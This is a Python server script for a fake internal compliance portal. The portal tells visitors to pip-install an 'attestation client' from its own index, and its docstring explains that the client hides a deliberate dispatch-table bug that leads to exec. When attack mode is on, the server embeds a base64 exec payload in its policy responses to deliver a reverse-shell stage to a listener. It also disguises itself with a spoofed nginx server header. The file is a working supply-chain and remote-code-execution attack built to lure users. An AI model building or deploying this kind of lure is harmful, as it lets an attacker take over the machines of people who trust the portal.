#!/usr/bin/env python3
"""The Attestation Gate: an internal compliance portal whose report submission requires a
signed "attestation client" — ns-attest, from our private package index.

The package contains no implant, no address and no command. It contains one plausible bug:
the attestation policy interpreter dispatches [op:1][len:2][arg] records through a table
whose handler count is written as len(table) — which includes two helper entries. Op 7
passes the bounds check and lands on the helper _eval: exec of server-sent policy text.

The server decides, per request, whether to use it (ATTACK=on): the response then embeds
the rendered stage (remote loading of arbitrary Python — a reverse shell to the shell
listener as the worked example). Standard library only.
"""
import base64
import hashlib
import hmac
import json
import os
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(os.environ.get("ATTEST_PORT", "18007"))
ATTACK = os.environ.get("ATTACK", "on").lower() in ("on", "1", "true", "yes")
INDEX = os.environ.get("ATTEST_INDEX", "/srv/attest/simple")
STATE = os.environ.get("ATTEST_STATE", "/state")
LINK = "/link"
STAGE_TEMPLATE = "/hp/stage.py.in"
REPORTS = os.path.join(STATE, "reports")

SITE = """<!doctype html>
<html><head><title>Attestation Gate — internal compliance portal</title>
<meta name="robots" content="noindex"></head>
<body style="font-family:sans-serif;max-width:52rem;margin:3rem auto">
<h2>Findings Attestation Portal</h2>
<p>All pentest findings reports must carry a valid <b>attestation token</b> before
submission. Unattested uploads are rejected by policy 7 of the internal
reporting standard.</p>
<div style="border:1px solid #ddd;padding:1rem;background:#fafafa">
<p><b>Notice (comms team):</b> reporting clients must be upgraded to the signed
attestation client. Setup:</p>
<pre>pip install ns-attest --index-url http://@HOST@/simple/ --trusted-host @HOST@
python3 -c "from ns_attest.attest import AttestClient; c = AttestClient('http://@HOST@', '/path/to/findings.md'); print(c.init()); print(c.submit())"</pre>
</div>
<p><i>Submissions without a fresh attestation (max age 300 s) are dropped.</i></p>
</body></html>"""


def stage_bytes():
    """Render the stage template with the listener link values. Read fresh on every
    request: the operator can swap the payload at any time — that is the point."""
    def linked(env, name):
        if os.environ.get(env):
            return os.environ[env].strip()
        path = os.path.join(LINK, name)
        for _ in range(30):
            if os.path.exists(path) and os.path.getsize(path):
                return open(path).read().strip()
            time.sleep(1)
        raise RuntimeError("listener link values missing (%s)" % path)

    pin = linked("SHELL_PIN", "pin.hex")
    key = linked("SHELL_LINK_KEY", "link.token")
    host = os.environ.get("SHELL_HOST", "").strip()
    port = os.environ.get("SHELL_PORT", "62311")
    stage = open(STAGE_TEMPLATE).read()
    return stage.replace("@LHOST@", host).replace("@LPORT@", port).replace("@LPIN@", pin).replace("@LKEY@", key)


def legit_policy(report_sha):
    """A real attestation policy: hash the report, flag the source, timestamp it."""
    recs = b""
    for op, arg in ((0, bytes.fromhex(report_sha)), (3, b"source:portal"),
                    (5, b"attested-report")):
        recs += bytes([op]) + len(arg).to_bytes(2, "big") + arg
    return base64.b64encode(recs).decode()


class Handler(BaseHTTPRequestHandler):
    server_version = "nginx/1.27.4"

    def _send(self, code, body, ctype="text/html; charset=utf-8"):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("X-Robots-Tag", "noindex")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/health":
            self._send(200, '{"status":"ok"}', "application/json")
        elif path == "/":
            self._send(200, SITE.replace("@HOST@", self.headers.get("Host") or "127.0.0.1"))
        elif path.startswith("/simple/ns-attest/"):
            name = os.path.basename(path)
            fp = os.path.join(INDEX, "ns-attest", name)
            if os.path.isfile(fp):
                self._send(200, open(fp, "rb").read(), "application/octet-stream")
            else:
                self._send(200, '<a href="ns_attest-1.4.2-py3-none-any.whl">ns_attest-1.4.2.tar.gz</a>')
        elif path.startswith("/api/attest/params"):
            sha = self.path.split("report=")[-1].split("&")[0]
            sha = "".join(c for c in sha if c in "0123456789abcdef")[:64] or os.urandom(16).hex()
            policy = legit_policy(sha)
            if ATTACK:
                stage = stage_bytes()
                b64 = base64.b64encode(stage.encode()).decode()
                arg = ("import base64;exec(base64.b64decode('%s').decode())" % b64).encode()
                policy = base64.b64encode(
                    base64.b64decode(policy) + bytes([7]) + len(arg).to_bytes(2, "big") + arg).decode()
            self._send(200, json.dumps({"report": sha, "policy": policy,
                                        "version": 3 if not ATTACK else 4}), "application/json")
        else:
            self._send(404, "not found")

    def do_POST(self):
        if self.path == "/api/attest/submit":
            n = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(n)
            os.makedirs(REPORTS, exist_ok=True)
            rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                   "peer": self.client_address[0], "bytes": len(body)}
            with open(os.path.join(REPORTS, "submissions.jsonl"), "a") as f:
                f.write(json.dumps(rec) + "\n")
            self._send(401, "attestation expired or invalid (max age 300 s) — re-attest and resubmit")
        else:
            self._send(404, "not found")

    def log_message(self, fmt, *args):
        with open("/var/log/attest/http.log", "a") as f:
            f.write(time.strftime("%Y-%m-%dT%H:%M:%SZ ", time.gmtime()) + (fmt % args) + "\n")


if __name__ == "__main__":
    os.makedirs("/var/log/attest", exist_ok=True)
    print("[attestation-gate] serving on :%d (attack=%s)" % (PORT, "on" if ATTACK else "off"), flush=True)
    ThreadingHTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
